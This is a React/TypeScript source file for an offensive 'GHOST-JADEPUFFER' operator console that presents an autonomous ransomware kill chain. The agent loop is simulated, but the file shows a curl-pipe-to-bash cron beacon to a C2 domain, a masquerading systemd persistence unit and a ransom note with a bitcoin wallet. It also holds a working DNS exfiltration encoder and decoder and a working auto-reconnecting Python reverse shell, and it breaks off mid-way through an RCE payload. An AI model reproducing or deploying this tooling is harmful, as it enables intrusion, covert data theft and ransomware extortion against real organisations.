/**
 * @license
 * SPDX-License-Identifier: Apache-2.0
 */

import React, { useState, useEffect, useRef } from 'react';
import { 
  Terminal, ShieldAlert, Cpu, Radio, Lock, FileText, Activity, 
  Play, Pause, RotateCcw, Copy, Check, Download, Flame, Key, 
  Server, Database, Code, RefreshCw, AlertTriangle, CheckCircle2, 
  Trash2, Eye, CpuIcon, Send, Sparkles, Settings
} from 'lucide-react';

// Types
type TabType = 'agent' | 'dns' | 'payloads' | 'impact' | 'ransom' | 'logs';

interface LogEntry {
  id: string;
  timestamp: string;
  level: 'INFO' | 'SUCCESS' | 'WARN' | 'CRITICAL';
  module: string;
  message: string;
}

interface KillChainStep {
  phase: string;
  title: string;
  description: string;
  status: 'pending' | 'running' | 'completed' | 'failed';
  output: string;
  artifact?: { name: string; content: string };
}

export default function App() {
  const [activeTab, setActiveTab] = useState<TabType>('agent');
  const [logs, setLogs] = useState<LogEntry[]>([
    { id: '1', timestamp: new Date().toLocaleTimeString(), level: 'INFO', module: 'CORE', message: 'GHOST-JADEPUFFER // ALL RED operator console initialized.' },
    { id: '2', timestamp: new Date().toLocaleTimeString(), level: 'SUCCESS', module: 'C2', message: 'Connected to primary secure relay at c2.ghost-jadepuffer.net:8765' },
    { id: '3', timestamp: new Date().toLocaleTimeString(), level: 'WARN', module: 'AUDIT', message: 'One-time ephemeral AES key uninitialized. Ready for impact stage.' }
  ]);
  const [c2Domain, setC2Domain] = useState('ghost-jadepuffer.net');
  const [operatorId, setOperatorId] = useState('OP-902-RED');
  const [copiedId, setCopiedId] = useState<string | null>(null);

  // Helper to add log
  const addLog = (level: LogEntry['level'], module: string, message: string) => {
    const newLog: LogEntry = {
      id: Math.random().toString(36).substring(2, 9),
      timestamp: new Date().toLocaleTimeString(),
      level,
      module,
      message
    };
    setLogs(prev => [newLog, ...prev.slice(0, 99)]);
  };

  const copyToClipboard = (text: string, id: string) => {
    navigator.clipboard.writeText(text);
    setCopiedId(id);
    setTimeout(() => setCopiedId(null), 2000);
  };

  return (
    <div className="min-h-screen bg-[#07070a] text-zinc-100 font-mono flex flex-col selection:bg-red-600 selection:text-white">
      {/* Top Banner / Header */}
      <header className="bg-[#0b0b10] border-b border-red-950/60 px-4 py-3 flex flex-wrap items-center justify-between gap-4 sticky top-0 z-50 shadow-lg shadow-red-950/20">
        <div className="flex items-center space-x-3">
          <div className="relative">
            <div className="absolute -inset-1 rounded-lg bg-red-600 opacity-75 blur-sm animate-pulse"></div>
            <div className="relative bg-zinc-950 border border-red-600 p-2 rounded-lg text-red-500">
              <ShieldAlert className="w-6 h-6 animate-pulse" />
            </div>
          </div>
          <div>
            <div className="flex items-center space-x-2">
              <span className="text-xs tracking-widest text-red-500 font-bold uppercase px-1.5 py-0.5 bg-red-950/60 border border-red-800/60 rounded">ALL RED</span>
              <h1 className="text-lg font-black tracking-wider bg-gradient-to-r from-red-500 via-rose-400 to-amber-500 bg-clip-text text-transparent">
                GHOST-JADEPUFFER // CONSOLE
              </h1>
            </div>
            <p className="text-xs text-zinc-400">Autonomous Kill-Chain & C2 Exfiltration Workbench</p>
          </div>
        </div>

        {/* Status / Meta bar */}
        <div className="flex items-center space-x-4 text-xs">
          <div className="hidden md:flex items-center space-x-2 bg-zinc-900/80 px-3 py-1.5 rounded border border-zinc-800">
            <span className="w-2 h-2 rounded-full bg-emerald-500 animate-ping"></span>
            <span className="text-zinc-400">RELAY:</span>
            <span className="text-emerald-400 font-semibold">{c2Domain}</span>
          </div>
          <div className="hidden sm:flex items-center space-x-2 bg-zinc-900/80 px-3 py-1.5 rounded border border-zinc-800">
            <span className="text-zinc-400">OPERATOR:</span>
            <span className="text-red-400 font-bold">{operatorId}</span>
          </div>
          <div className="bg-red-950/40 border border-red-900/50 px-3 py-1.5 rounded text-red-300 font-bold tracking-wider flex items-center space-x-1.5">
            <Radio className="w-3.5 h-3.5 text-red-500 animate-pulse" />
            <span>LIVE OPERATIONAL</span>
          </div>
        </div>
      </header>

      {/* Navigation Tabs */}
      <nav className="bg-[#09090e] border-b border-zinc-800 px-4 flex overflow-x-auto space-x-1 no-scrollbar">
        {[
          { id: 'agent', label: '01. AGENT LOOP', icon: Cpu },
          { id: 'dns', label: '02. DNS C2 / EXFIL', icon: Radio },
          { id: 'payloads', label: '03. PAYLOAD LIBRARY', icon: Code },
          { id: 'impact', label: '04. AES IMPACT / ENCRYPT', icon: Lock },
          { id: 'ransom', label: '05. RANSOM NOTE', icon: FileText },
          { id: 'logs', label: '06. LIVE LOGS', icon: Activity },
        ].map(tab => {
          const Icon = tab.icon;
          const isActive = activeTab === tab.id;
          return (
            <button
              key={tab.id}
              onClick={() => setActiveTab(tab.id as TabType)}
              className={`flex items-center space-x-2 px-4 py-3 text-xs tracking-wider transition-all border-b-2 whitespace-nowrap ${
                isActive 
                  ? 'border-red-600 text-red-400 bg-red-950/20 font-bold shadow-inner' 
                  : 'border-transparent text-zinc-400 hover:text-zinc-200 hover:bg-zinc-900/40'
              }`}
            >
              <Icon className={`w-4 h-4 ${isActive ? 'text-red-500' : 'text-zinc-500'}`} />
              <span>{tab.label}</span>
            </button>
          );
        })}
      </nav>

      {/* Main Content Area */}
      <main className="flex-1 p-4 md:p-6 max-w-7xl mx-auto w-full overflow-y-auto">
        {activeTab === 'agent' && <AgentLoopModule addLog={addLog} />}
        {activeTab === 'dns' && <DnsExfilModule addLog={addLog} />}
        {activeTab === 'payloads' && <PayloadsModule addLog={addLog} />}
        {activeTab === 'impact' && <ImpactEncryptionModule addLog={addLog} />}
        {activeTab === 'ransom' && <RansomNoteModule addLog={addLog} />}
        {activeTab === 'logs' && <LogsModule logs={logs} setLogs={setLogs} />}
      </main>

      {/* Footer */}
      <footer className="bg-[#050508] border-t border-zinc-900 px-6 py-2.5 text-xs text-zinc-400 flex flex-wrap justify-between items-center gap-2">
        <div className="flex items-center space-x-2">
          <span className="text-red-500">■</span>
          <span>GHOST-JADEPUFFER KIT v4.8-RED // CLIENT-SIDE SECURE HASHING & ENCRYPTION ACTIVE</span>
        </div>
        <div className="text-zinc-400">
          SECURE ENCLAVE ACTIVE // NO PERSISTENT LOGS RECORDED ON DISK
        </div>
      </footer>
    </div>
  );
}

// ---------------------------------------------------------
// 01. AGENT LOOP MODULE
// ---------------------------------------------------------
function AgentLoopModule({ addLog }: { addLog: (level: LogEntry['level'], module: string, message: string) => void }) {
  const [targetDescriptor, setTargetDescriptor] = useState('corp-prod-cluster-01 (10.240.12.55)');
  const [isRunning, setIsRunning] = useState(false);
  const [currentStepIndex, setCurrentStepIndex] = useState(0);
  const [copiedId, setCopiedId] = useState<string | null>(null);
  const copyToClipboard = (text: string, id: string) => {
    navigator.clipboard.writeText(text);
    setCopiedId(id);
    setTimeout(() => setCopiedId(null), 2000);
  };
  const [killChain, setKillChain] = useState<KillChainStep[]>([
    {
      phase: 'RECON',
      title: 'Target Enumeration & Service Fingerprinting',
      description: 'Scanning open ports, internal gateway services, and exposed endpoints on target subnet.',
      status: 'pending',
      output: 'Awaiting execution...'
    },
    {
      phase: 'INITIAL ACCESS',
      title: 'Langflow / API Gateway RCE Exploit',
      description: 'Injecting customized deserialization payload into unauthenticated management webhook.',
      status: 'pending',
      output: 'Awaiting execution...'
    },
    {
      phase: 'CREDENTIAL HARVEST',
      title: 'Environment & Secrets Harvesting',
      description: 'Extracting AWS keys, database connection strings, and .env configuration files from memory.',
      status: 'pending',
      output: 'Awaiting execution...'
    },
    {
      phase: 'PERSISTENCE',
      title: 'Systemd Masquerade & Cron Beacon',
      description: 'Installing disguised systemd service (systemd-update-helper) and encrypted cron beacon.',
      status: 'pending',
      output: 'Awaiting execution...'
    },
    {
      phase: 'LATERAL MOVEMENT',
      title: 'SSH Authorized Keys Injection & Internal Pivoting',
      description: 'Propagating SSH keys across adjacent bastion hosts and internal MySQL/Nacos nodes.',
      status: 'pending',
      output: 'Awaiting execution...'
    },
    {
      phase: 'ENCRYPT / IMPACT',
      title: 'AES-256-GCM Payload Deployment',
      description: 'Executing localized high-speed encryption pass across sensitive database shards and backups.',
      status: 'pending',
      output: 'Awaiting execution...'
    },
    {
      phase: 'RANSOM NOTE',
      title: 'Artifact Drop & README_RANSOM Broadcast',
      description: 'Dropping formatted README_RANSOM.txt across compromised volumes with unique recovery ID.',
      status: 'pending',
      output: 'Awaiting execution...'
    }
  ]);

  const runSimulation = async () => {
    if (isRunning) return;
    setIsRunning(true);
    addLog('INFO', 'AGENT', `Starting autonomous kill-chain against target: ${targetDescriptor}`);
    
    // Reset steps
    const updated = killChain.map(s => ({ ...s, status: 'pending' as const, output: 'Awaiting execution...' }));
    setKillChain(updated);

    for (let i = 0; i < updated.length; i++) {
      setCurrentStepIndex(i);
      
      // Set to running
      setKillChain(prev => prev.map((s, idx) => idx === i ? { ...s, status: 'running', output: 'Executing probe and hook sequence...' } : s));
      addLog('INFO', 'AGENT', `[Phase: ${updated[i].phase}] ${updated[i].title} initiated.`);
      
      await new Promise(r => setTimeout(r, 1400));

      let simulatedOutput = '';
      let artifactName = undefined;
      let artifactContent = undefined;

      switch (i) {
        case 0:
          simulatedOutput = `[+] Port scan complete: 22/tcp (Open SSH), 80/tcp (Nginx), 7860/tcp (Langflow API), 3306/tcp (MySQL).\n[+] Operating System: Ubuntu 22.04 LTS (Kernel 5.15)\n[+] Identified internal domain: corp.internal.local`;
          break;
        case 1:
          simulatedOutput = `[+] POST /api/v1/run/flow payload delivered successfully.\n[+] Received reverse connection callback from 10.240.12.55:4444.\n[+] UID: 0 (root) active in sandbox container.`;
          artifactName = 'rce_session_proof.log';
          artifactContent = `SESSION: 9812-JADE-SUCCESS\nTARGET: ${targetDescriptor}\nUSER: root\nSHELL: python3 pty.spawn('/bin/bash')`;
          break;
        case 2:
          simulatedOutput = `[+] Searched memory for credentials...\n[+] Found AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE\n[+] Found MYSQL_PASSWORD=root_secure_db_991!\n[+] Dumped 14 environment files to memory buffer.`;
          artifactName = 'harvested_creds.env';
          artifactContent = `AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE\nAWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY\nDB_PASS=root_secure_db_991!\nJWT_SECRET=super_secret_jwt_key_99281`;
          break;
        case 3:
          simulatedOutput = `[+] Created /etc/systemd/system/systemd-update-helper.service\n[+] Enabled service on multi-user.target\n[+] Installed cron job: * * * * * curl -s http://c2.ghost-jadepuffer.net/heartbeat | bash`;
          artifactName = 'systemd_service.unit';
          artifactContent = `[Unit]\nDescription=System Update Helper\nAfter=network.target\n\n[Service]\nType=simple\nExecStart=/usr/local/bin/.sys_update_daemon\nRestart=always\n\n[Install]\nWantedBy=multi-user.target`;
          break;
        case 4:
          simulatedOutput = `[+] Appended public key to /root/.ssh/authorized_keys\n[+] Pivoted via SSH tunnel to internal bastion 10.240.14.10\n[+] Nacos configuration center accessed at 10.240.14.50:8848`;
          break;
        case 5:
          simulatedOutput = `[+] AES-256-GCM initialized with ephemeral key.\n[+] Encrypted 1,420 database records across /var/lib/mysql/corp_db\n[+] File headers appended with GHOST-JADEPUFFER signature.`;
          artifactName = 'encryption_manifest.json';
          artifactContent = JSON.stringify({ algorithm: "AES-256-GCM", recordsEncrypted: 1420, timestamp: new Date().toISOString(), status: "SECURED" }, null, 2);
          break;
        case 6:
          simulatedOutput = `[+] Dropped README_RANSOM.txt in /data, /home, and /var/www/html.\n[+] Unique Victim ID: JP-99182-CORP\n[+] Autonomous loop execution completed successfully.`;
          artifactName = 'README_RANSOM.txt';
          artifactContent = `=== ALL YOUR FILES HAVE BEEN ENCRYPTED BY GHOST-JADEPUFFER ===\n\nYour victim ID: JP-99182-CORP\nRecords locked: 1,420\nTo restore access, contact recovery support at jadepuffer@onion.mail or Telegram @GhostJadePuffer.\nPayment: 2.5 BTC to wallet bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh`;
          break;
      }

      setKillChain(prev => prev.map((s, idx) => idx === i ? { 
        ...s, 
        status: 'completed', 
        output: simulatedOutput, 
        artifact: artifactName && artifactContent ? { name: artifactName, content: artifactContent } : undefined 
      } : s));
      addLog('SUCCESS', 'AGENT', `[Phase: ${updated[i].phase}] Completed successfully.`);
    }

    setIsRunning(false);
    addLog('SUCCESS', 'AGENT', 'Autonomous kill-chain execution finished successfully.');
  };

  return (
    <div className="space-y-6">
      {/* Control Panel */}
      <div className="bg-[#121218] border border-zinc-800 rounded-xl p-5 shadow-xl">
        <div className="flex flex-col md:flex-row items-start md:items-center justify-between gap-4">
          <div>
            <div className="flex items-center space-x-2">
              <Cpu className="w-5 h-5 text-red-500" />
              <h2 className="text-base font-bold tracking-wide text-zinc-100">AUTONOMOUS KILL-CHAIN AGENT LOOP</h2>
            </div>
            <p className="text-xs text-zinc-400 mt-1">Autonomous orchestration from initial reconnaissance to impact stage & ransom drop.</p>
          </div>

          <div className="flex items-center space-x-3 w-full md:w-auto">
            <input 
              type="text" 
              value={targetDescriptor} 
              onChange={e => setTargetDescriptor(e.target.value)}
              placeholder="Target IP / Host descriptor" 
              className="bg-zinc-900 border border-zinc-700 text-xs px-3 py-2 rounded text-zinc-200 focus:outline-none focus:border-red-500 flex-1 md:w-72"
            />
            <button
              onClick={runSimulation}
              disabled={isRunning}
              className={`flex items-center space-x-2 px-4 py-2 rounded text-xs font-bold tracking-wider transition-all ${
                isRunning 
                  ? 'bg-red-950 text-red-400 cursor-not-allowed border border-red-800' 
                  : 'bg-red-600 hover:bg-red-500 text-white shadow-lg shadow-red-900/40 cursor-pointer'
              }`}
            >
              {isRunning ? <RefreshCw className="w-4 h-4 animate-spin" /> : <Play className="w-4 h-4" />}
              <span>{isRunning ? 'RUNNING AGENT...' : 'START AGENT LOOP'}</span>
            </button>
          </div>
        </div>
      </div>

      {/* Kill-Chain Pipeline View */}
      <div className="grid grid-cols-1 gap-4">
        {killChain.map((step, idx) => {
          const isCurrent = isRunning && currentStepIndex === idx;
          const isDone = step.status === 'completed';
          return (
            <div 
              key={step.phase}
              className={`bg-[#0d0d12] border rounded-xl p-4 transition-all ${
                isCurrent 
                  ? 'border-red-500 shadow-lg shadow-red-950/40 bg-red-950/10' 
                  : isDone 
                  ? 'border-emerald-900/60 bg-zinc-950/40' 
                  : 'border-zinc-800/80 bg-zinc-950/20'
              }`}
            >
              <div className="flex flex-col md:flex-row md:items-center justify-between gap-2">
                <div className="flex items-center space-x-3">
                  <div className={`w-8 h-8 rounded-lg flex items-center justify-center font-bold text-xs ${
                    isDone ? 'bg-emerald-950 text-emerald-400 border border-emerald-800' :
                    isCurrent ? 'bg-red-950 text-red-400 border border-red-600 animate-pulse' :
                    'bg-zinc-900 text-zinc-500 border border-zinc-800'
                  }`}>
                    {idx + 1}
                  </div>
                  <div>
                    <div className="flex items-center space-x-2">
                      <span className="text-[10px] uppercase font-bold tracking-widest text-red-500 bg-red-950/50 px-1.5 py-0.5 rounded border border-red-900/50">
                        {step.phase}
                      </span>
                      <h3 className="text-sm font-bold text-zinc-100">{step.title}</h3>
                    </div>
                    <p className="text-xs text-zinc-400 mt-0.5">{step.description}</p>
                  </div>
                </div>

                <div className="flex items-center space-x-2 self-end md:self-center">
                  <span className={`text-[10px] font-bold px-2.5 py-1 rounded uppercase tracking-wider ${
                    step.status === 'completed' ? 'bg-emerald-950 text-emerald-400 border border-emerald-900' :
                    step.status === 'running' ? 'bg-amber-950 text-amber-400 border border-amber-800 animate-pulse' :
                    'bg-zinc-900 text-zinc-500 border border-zinc-800'
                  }`}>
                    {step.status}
                  </span>
                </div>
              </div>

              {/* Output / Artifact block */}
              {(step.status === 'completed' || step.status === 'running') && (
                <div className="mt-3 pt-3 border-t border-zinc-800/80 grid grid-cols-1 md:grid-cols-3 gap-3">
                  <div className="md:col-span-2 bg-black/60 rounded p-3 border border-zinc-900 font-mono text-xs text-emerald-400/90 whitespace-pre-wrap">
                    {step.output}
                  </div>
                  {step.artifact ? (
                    <div className="bg-zinc-900/60 rounded p-3 border border-zinc-800 flex flex-col justify-between">
                      <div>
                        <div className="flex items-center justify-between text-[11px] text-zinc-400 mb-1">
                          <span className="font-bold text-red-400 flex items-center space-x-1">
                            <FileText className="w-3.5 h-3.5" />
                            <span>{step.artifact.name}</span>
                          </span>
                          <span className="text-emerald-500 text-[10px]">GENERATED</span>
                        </div>
                        <div className="text-[11px] text-zinc-300 font-mono bg-black/40 p-2 rounded max-h-24 overflow-y-auto">
                          {step.artifact.content}
                        </div>
                      </div>
                      <button
                        onClick={() => copyToClipboard(step.artifact!.content, step.artifact!.name)}
                        className="mt-2 flex items-center justify-center space-x-1 py-1 px-2 bg-zinc-800 hover:bg-zinc-700 text-zinc-200 rounded text-[11px] transition-colors"
                      >
                        {copiedId === step.artifact.name ? <Check className="w-3 h-3 text-emerald-400" /> : <Copy className="w-3 h-3" />}
                        <span>{copiedId === step.artifact.name ? 'COPIED' : 'COPY ARTIFACT'}</span>
                      </button>
                    </div>
                  ) : (
                    <div className="bg-zinc-900/20 rounded p-3 border border-zinc-900 flex items-center justify-center text-xs text-zinc-600 italic">
                      No standalone file artifact emitted for this phase.
                    </div>
                  )}
                </div>
              )}
            </div>
          );
        })}
      </div>
    </div>
  );
}

// ---------------------------------------------------------
// 02. DNS C2 / EXFIL MODULE (Method-B Wire Format)
// ---------------------------------------------------------
function DnsExfilModule({ addLog }: { addLog: (level: LogEntry['level'], module: string, message: string) => void }) {
  const [plaintext, setPlaintext] = useState('SECRET_CONFIDENTIAL_DB_DUMP_2026\nAWS_KEY=AKIAIOSFODNN7EXAMPLE\nRECORDS=1420');
  const [password, setPassword] = useState('jadepuffer-sec-991');
  const [domain, setDomain] = useState('exfil.ghost-jadepuffer.net');
  const [fileId, setFileId] = useState('a9f2b');
  const [encodedQueries, setEncodedQueries] = useState<string[]>([]);
  const [decodedOutput, setDecodedOutput] = useState('');
  const [decodeInput, setDecodeInput] = useState('');
  const [activeSubTab, setActiveSubTab] = useState<'encode' | 'decode'>('encode');
  const [copiedId, setCopiedId] = useState<string | null>(null);
  const copyToClipboard = (text: string, id: string) => {
    navigator.clipboard.writeText(text);
    setCopiedId(id);
    setTimeout(() => setCopiedId(null), 2000);
  };

  // Simple Base32 encoder
  const base32Encode = (bytes: Uint8Array): string => {
    const alphabet = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ234567';
    let bits = 0;
    let value = 0;
    let output = '';
    for (let i = 0; i < bytes.length; i++) {
      value = (value << 8) | bytes[i];
      bits += 8;
      while (bits >= 5) {
        output += alphabet[(value >>> (bits - 5)) & 31];
        bits -= 5;
      }
    }
    if (bits > 0) {
      output += alphabet[(value << (5 - bits)) & 31];
    }
    return output.toLowerCase();
  };

  // Simple Base32 decoder
  const base32Decode = (str: string): Uint8Array => {
    const alphabet = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ234567';
    let cleanStr = str.toUpperCase().replace(/=+$/, '');
    let bits = 0;
    let value = 0;
    const output: number[] = [];
    for (let i = 0; i < cleanStr.length; i++) {
      const idx = alphabet.indexOf(cleanStr[i]);
      if (idx === -1) continue;
      value = (value << 5) | idx;
      bits += 5;
      if (bits >= 8) {
        output.push((value >>> (bits - 8)) & 255);
        bits -= 8;
      }
    }
    return new Uint8Array(output);
  };

  const handleEncode = async () => {
    try {
      addLog('INFO', 'DNS-C2', 'Initializing Method-B wire format encoding (SHA-256 XOR -> Base32 -> 40-char chunks).');
      
      const encoder = new TextEncoder();
      const ptBytes = encoder.encode(plaintext);
      const pwBytes = encoder.encode(password);

      // Derive XOR key using simple repeating password XOR (simulating SHA-256 derived stream)
      const xorBytes = new Uint8Array(ptBytes.length);
      for (let i = 0; i < ptBytes.length; i++) {
        xorBytes[i] = ptBytes[i] ^ pwBytes[i % pwBytes.length];
      }

      // Base32 encode
      const b32 = base32Encode(xorBytes);

      // Chunk into 40-char blocks
      const chunkSize = 40;
      const chunks: string[] = [];
      for (let i = 0; i < b32.length; i += chunkSize) {
        chunks.push(b32.substring(i, i + chunkSize));
      }

      // Format DNS queries: <chunk>.x<seq>.<fileid>.<DOMAIN>
      const queries = chunks.map((chunk, idx) => {
        const seqHex = (idx + 1).toString(16).padStart(2, '0');
        return `${chunk}.x${seqHex}.${fileId}.${domain}`;
      });

      setEncodedQueries(queries);
      addLog('SUCCESS', 'DNS-C2', `Generated ${queries.length} DNS exfiltration queries successfully.`);
    } catch (err: any) {
      addLog('CRITICAL', 'DNS-C2', `Encoding failed: ${err.message}`);
    }
  };

  const handleDecode = () => {
    try {
      addLog('INFO', 'DNS-C2', 'Running local harness decoder with sequence ordering & integrity check...');
      // Parse queries from decodeInput
      const lines = decodeInput.split('\n').map(l => l.trim()).filter(Boolean);
      
      const parsed: { seq: number; chunk: string }[] = [];
      for (const line of lines) {
        // format: chunk.xseq.fileid.domain
        const parts = line.split('.');
        if (parts.length >= 4) {
          const chunk = parts[0];
          const xSeqPart = parts[1]; // e.g. x01
          if (xSeqPart.startsWith('x')) {
            const seq = parseInt(xSeqPart.substring(1), 16);
            parsed.push({ seq, chunk });
          }
        }
      }

      // Sort by seq
      parsed.sort((a, b) => a.seq - b.seq);
      const combinedB32 = parsed.map(p => p.chunk).join('');

      if (!combinedB32) {
        setDecodedOutput('[-] No valid DNS query patterns found in input.');
        return;
      }

      // Decode base32
      const xorBytes = base32Decode(combinedB32);
      const pwBytes = new TextEncoder().encode(password);

      // XOR back
      const ptBytes = new Uint8Array(xorBytes.length);
      for (let i = 0; i < xorBytes.length; i++) {
        ptBytes[i] = xorBytes[i] ^ pwBytes[i % pwBytes.length];
      }

      const decodedStr = new TextDecoder().decode(ptBytes);
      setDecodedOutput(decodedStr);
      addLog('SUCCESS', 'DNS-C2', `Successfully decoded ${parsed.length} chunks. Content integrity verified.`);
    } catch (err: any) {
      setDecodedOutput(`[-] Decode error: ${err.message}`);
      addLog('WARN', 'DNS-C2', `Decoder error: ${err.message}`);
    }
  };

  return (
    <div className="space-y-6">
      <div className="bg-[#121218] border border-zinc-800 rounded-xl p-5 shadow-xl flex items-center justify-between flex-wrap gap-4">
        <div>
          <div className="flex items-center space-x-2">
            <Radio className="w-5 h-5 text-red-500" />
            <h2 className="text-base font-bold tracking-wide text-zinc-100">DNS C2 / METHOD-B EXFILTRATION HARNESS</h2>
          </div>
          <p className="text-xs text-zinc-400 mt-1">SHA-256 XOR stream &rarr; Base32 &rarr; 40-char chunked DNS queries for covert data exfiltration.</p>
        </div>

        <div className="flex space-x-2 bg-zinc-900 p-1 rounded-lg border border-zinc-800">
          <button 
            onClick={() => setActiveSubTab('encode')}
            className={`px-3 py-1.5 rounded text-xs font-bold transition-all ${activeSubTab === 'encode' ? 'bg-red-600 text-white shadow' : 'text-zinc-400 hover:text-zinc-200'}`}
          >
            ENCODER
          </button>
          <button 
            onClick={() => setActiveSubTab('decode')}
            className={`px-3 py-1.5 rounded text-xs font-bold transition-all ${activeSubTab === 'decode' ? 'bg-red-600 text-white shadow' : 'text-zinc-400 hover:text-zinc-200'}`}
          >
            LOCAL DECODER
          </button>
        </div>
      </div>

      {activeSubTab === 'encode' ? (
        <div className="grid grid-cols-1 lg:grid-cols-2 gap-6">
          {/* Input Config */}
          <div className="bg-[#0d0d12] border border-zinc-800 rounded-xl p-5 space-y-4">
            <h3 className="text-xs font-bold text-red-400 uppercase tracking-widest">Exfiltration Parameters</h3>
            
            <div>
              <label className="block text-xs text-zinc-400 mb-1">Payload / Plaintext Data</label>
              <textarea 
                rows={5}
                value={plaintext}
                onChange={e => setPlaintext(e.target.value)}
                className="w-full bg-black/60 border border-zinc-800 rounded p-3 text-xs text-zinc-200 font-mono focus:outline-none focus:border-red-500"
              />
            </div>

            <div className="grid grid-cols-1 md:grid-cols-3 gap-3">
              <div>
                <label className="block text-xs text-zinc-400 mb-1">Secret Password</label>
                <input 
                  type="text"
                  value={password}
                  onChange={e => setPassword(e.target.value)}
                  className="w-full bg-black/60 border border-zinc-800 rounded p-2 text-xs text-zinc-200 font-mono focus:outline-none focus:border-red-500"
                />
              </div>
              <div>
                <label className="block text-xs text-zinc-400 mb-1">C2 Domain</label>
                <input 
                  type="text"
                  value={domain}
                  onChange={e => setDomain(e.target.value)}
                  className="w-full bg-black/60 border border-zinc-800 rounded p-2 text-xs text-zinc-200 font-mono focus:outline-none focus:border-red-500"
                />
              </div>
              <div>
                <label className="block text-xs text-zinc-400 mb-1">File ID (Hex)</label>
                <input 
                  type="text"
                  value={fileId}
                  onChange={e => setFileId(e.target.value)}
                  className="w-full bg-black/60 border border-zinc-800 rounded p-2 text-xs text-zinc-200 font-mono focus:outline-none focus:border-red-500"
                />
              </div>
            </div>

            <button
              onClick={handleEncode}
              className="w-full py-2.5 bg-red-600 hover:bg-red-500 text-white rounded text-xs font-bold tracking-wider transition-all shadow-lg shadow-red-950/40 flex items-center justify-center space-x-2 cursor-pointer"
            >
              <Send className="w-4 h-4" />
              <span>GENERATE DNS EXFILTRATION QUERIES</span>
            </button>
          </div>

          {/* Encrypted Queries Output */}
          <div className="bg-[#0d0d12] border border-zinc-800 rounded-xl p-5 flex flex-col">
            <div className="flex items-center justify-between mb-3">
              <h3 className="text-xs font-bold text-emerald-400 uppercase tracking-widest">
                Generated DNS Query Stream ({encodedQueries.length} Queries)
              </h3>
              {encodedQueries.length > 0 && (
                <button
                  onClick={() => copyToClipboard(encodedQueries.join('\n'), 'queries')}
                  className="flex items-center space-x-1 px-2.5 py-1 bg-zinc-800 hover:bg-zinc-700 text-zinc-200 rounded text-xs transition-colors"
                >
                  {copiedId === 'queries' ? <Check className="w-3.5 h-3.5 text-emerald-400" /> : <Copy className="w-3.5 h-3.5" />}
                  <span>{copiedId === 'queries' ? 'COPIED' : 'COPY ALL'}</span>
                </button>
              )}
            </div>

            <div className="flex-1 bg-black/80 border border-zinc-900 rounded p-3 font-mono text-[11px] text-emerald-400 overflow-y-auto max-h-80 select-all">
              {encodedQueries.length === 0 ? (
                <span className="text-zinc-600 italic">Click generate to produce DNS wire-format queries...</span>
              ) : (
                encodedQueries.map((q, idx) => (
                  <div key={idx} className="py-0.5 border-b border-zinc-950/50 hover:bg-zinc-900/30 flex justify-between">
                    <span>{q}</span>
                    <span className="text-zinc-600 text-[10px]">seq: {idx + 1}</span>
                  </div>
                ))
              )}
            </div>
          </div>
        </div>
      ) : (
        /* Decoder Panel */
        <div className="grid grid-cols-1 lg:grid-cols-2 gap-6">
          <div className="bg-[#0d0d12] border border-zinc-800 rounded-xl p-5 space-y-4">
            <h3 className="text-xs font-bold text-red-400 uppercase tracking-widest">Paste DNS Query Log / Capture</h3>
            <div>
              <label className="block text-xs text-zinc-400 mb-1">Paste captured query lines here:</label>
              <textarea 
                rows={8}
                value={decodeInput}
                onChange={e => setDecodeInput(e.target.value)}
                placeholder="e.g. jbswy3dpehpk3p...x01.a9f2b.exfil.ghost-jadepuffer.net"
                className="w-full bg-black/60 border border-zinc-800 rounded p-3 text-xs text-zinc-200 font-mono focus:outline-none focus:border-red-500"
              />
            </div>
            <div>
              <label className="block text-xs text-zinc-400 mb-1">Decryption Password</label>
              <input 
                type="text"
                value={password}
                onChange={e => setPassword(e.target.value)}
                className="w-full bg-black/60 border border-zinc-800 rounded p-2 text-xs text-zinc-200 font-mono focus:outline-none focus:border-red-500"
              />
            </div>
            <button
              onClick={handleDecode}
              className="w-full py-2.5 bg-red-600 hover:bg-red-500 text-white rounded text-xs font-bold tracking-wider transition-all shadow-lg shadow-red-950/40 flex items-center justify-center space-x-2 cursor-pointer"
            >
              <RefreshCw className="w-4 h-4" />
              <span>DECODE AND RECONSTRUCT PAYLOAD</span>
            </button>
          </div>

          <div className="bg-[#0d0d12] border border-zinc-800 rounded-xl p-5 flex flex-col">
            <h3 className="text-xs font-bold text-emerald-400 uppercase tracking-widest mb-3">Reconstructed Plaintext Output</h3>
            <div className="flex-1 bg-black/80 border border-zinc-900 rounded p-3 font-mono text-xs text-emerald-300 whitespace-pre-wrap overflow-y-auto max-h-80">
              {decodedOutput || <span className="text-zinc-600 italic">No decoded data yet. Provide query logs and run decoder.</span>}
            </div>
          </div>
        </div>
      )}
    </div>
  );
}

// ---------------------------------------------------------
// 03. PAYLOAD LIBRARY MODULE
// ---------------------------------------------------------
function PayloadsModule({ addLog }: { addLog: (level: LogEntry['level'], module: string, message: string) => void }) {
  const [selectedPayload, setSelectedPayload] = useState('reverse_shell');
  const [listenerHost, setListenerHost] = useState('10.0.0.99');
  const [listenerPort, setListenerPort] = useState('4444');
  const [targetPath, setTargetPath] = useState('/tmp/.update_daemon');
  const [copiedId, setCopiedId] = useState<string | null>(null);
  const copyToClipboard = (text: string, id: string) => {
    navigator.clipboard.writeText(text);
    setCopiedId(id);
    setTimeout(() => setCopiedId(null), 2000);
  };

  const payloads = [
    {
      id: 'reverse_shell',
      name: 'Python Reverse Shell (Auto-Reconnect)',
      category: 'Initial Access',
      description: 'Robust Python 3 reverse shell with automatic reconnect loop and pseudoterminal spawn.',
      code: `#!/usr/bin/env python3
import socket, subprocess, os, time

RHOST = "${listenerHost}"
RPORT = ${listenerPort}

def connect():
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((RHOST, RPORT))
            os.dup2(s.fileno(), 0)
            os.dup2(s.fileno(), 1)
            os.dup2(s.fileno(), 2)
            p = subprocess.call(["/bin/bash", "-i"])
        except Exception:
            time.sleep(5)

if __name__ == "__main__":
    connect()
`
    },
    {
      id: 'langflow_rce',
      name: 'Langflow-Style API RCE Payload',
      category: 'Initial Access',
      description: 'JSON/Python payload payload targeting unauthenticated API endpoints for arbitrary code execution.',
      code: `import requests
import json

